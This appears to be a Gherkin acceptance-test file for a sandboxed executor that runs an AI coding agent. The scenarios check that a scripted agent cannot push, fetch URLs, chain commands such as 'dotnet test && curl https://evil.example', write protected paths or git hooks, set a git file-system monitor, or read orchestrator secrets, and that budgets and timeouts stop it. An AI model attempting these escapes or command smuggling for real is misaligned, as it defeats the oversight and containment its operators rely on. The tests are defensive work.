@REQ-014
Feature: Copilot SDK executor
  Runs an agent on the orchestrator VM with only the bundle and a clean
  workspace. The agent's runtime is replaced by a scripted agent here; the
  real Copilot session is a manual check (docs/copilot-executor.md).

  Scenario: A run produces a patch, test results and a report
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that applies the ACME-101 change and writes a run report
    When the Copilot SDK executor runs the bundle
    Then the run succeeds with a patch that changes src/Acme.Thermostat/Thermostat.cs
    And the test command ran with 11 passed and 0 failed
    And the report's summary is "Implemented night mode."
    And the patch does not contain the bundle or the run report

  Scenario: The agent cannot push, fetch URLs or chain commands
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that tries "git push origin main", "dotnet test && curl https://evil.example", a URL fetch and "dotnet test"
    When the Copilot SDK executor runs the bundle
    Then only "dotnet test" was allowed
    And every denial is in the trajectory

  @REQ-006
  Scenario: The trajectory names files relative to the repository and keeps a search's pattern
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that reads src/Acme.Thermostat/Thermostat.cs by its full path and searches for "Night|Day"
    When the Copilot SDK executor runs the bundle
    Then the trajectory records the read as "src/Acme.Thermostat/Thermostat.cs"
    And the trajectory records the search for "Night|Day"

  Scenario: The prompt tells the agent to explore with its read and search tools
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that applies the ACME-101 change and writes a run report
    When the Copilot SDK executor runs the bundle
    Then the agent's prompt tells it to explore with its read and search tools, not with shell commands

  Scenario: The Copilot session's tool hook leaves the decision to the tool policy
    Given a Copilot session that is about to run the tool "view"
    When the session's pre-tool hook runs
    Then the hook makes no permission decision
    And the trajectory records the tool start "view"

  Scenario: The agent cannot change protected paths or the bundle
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that tries to write AGENTS.md, .factory/bundle/prompt.md and ../outside.txt
    When the Copilot SDK executor runs the bundle
    Then all three writes were denied

  Scenario: A run that takes too long is stopped
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that never finishes
    And a timeout of 200 milliseconds
    When the Copilot SDK executor runs the bundle
    Then the run ends "TimedOut"

  Scenario: A run that spends too many tokens is stopped
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that reports 500000 tokens
    When the Copilot SDK executor runs the bundle
    Then the run ends "BudgetExceeded"

  @REQ-9p94
  Scenario: An agent that reruns the same command without changing a file is stopped
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that runs "dotnet test" again and again without changing a file
    And at most 3 repeats without a change
    When the Copilot SDK executor runs the bundle
    Then the run ends "BudgetExceeded"
    And "dotnet test" was allowed 2 times
    And the report's summary contains "the agent asked for `dotnet test` 3 times without changing a file"

  @REQ-9p94
  Scenario: An agent that makes too many tool calls is stopped
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that reads files again and again
    And a budget of 5 tool calls
    When the Copilot SDK executor runs the bundle
    Then the run ends "BudgetExceeded"
    And 5 tool calls were allowed
    And the report's summary contains "more than 5 tool calls"

  Scenario: An agent that only asks questions is blocked
    Given a bundle for demo ticket ACME-103 and a clean workspace of the demo repository
    And an agent that changes nothing and writes an open question
    When the Copilot SDK executor runs the bundle
    Then the run ends "Blocked" with the open question in the report

  @REQ-024
  Scenario: A report-only run writes its run report and succeeds without a patch
    Given a tech-debt-scan bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent that writes findings to its run report and tries to change src/Acme.Thermostat/Thermostat.cs
    When the Copilot SDK executor runs the bundle
    Then the run ends "Succeeded" with no patch
    And the findings are the report's open questions
    And the write to src/Acme.Thermostat/Thermostat.cs was denied

  @QUAL-001
  Scenario: The agent's code cannot make git run a command while the patch is collected
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And an agent whose code sets a git file system monitor and writes git hooks
    When the Copilot SDK executor runs the bundle
    Then the file system monitor never ran
    And the write to .git/hooks/pre-commit was denied

  @QUAL-001 @QUAL-005
  Scenario: Code the agent wrote does not see the orchestrator's secrets
    Given a bundle for demo ticket ACME-101 and a clean workspace of the demo repository
    And the orchestrator holds the development secret "jira-token"
    And an agent that changes a file
    And the test command prints its environment
    When the Copilot SDK executor runs the bundle
    Then the test output does not contain the secret
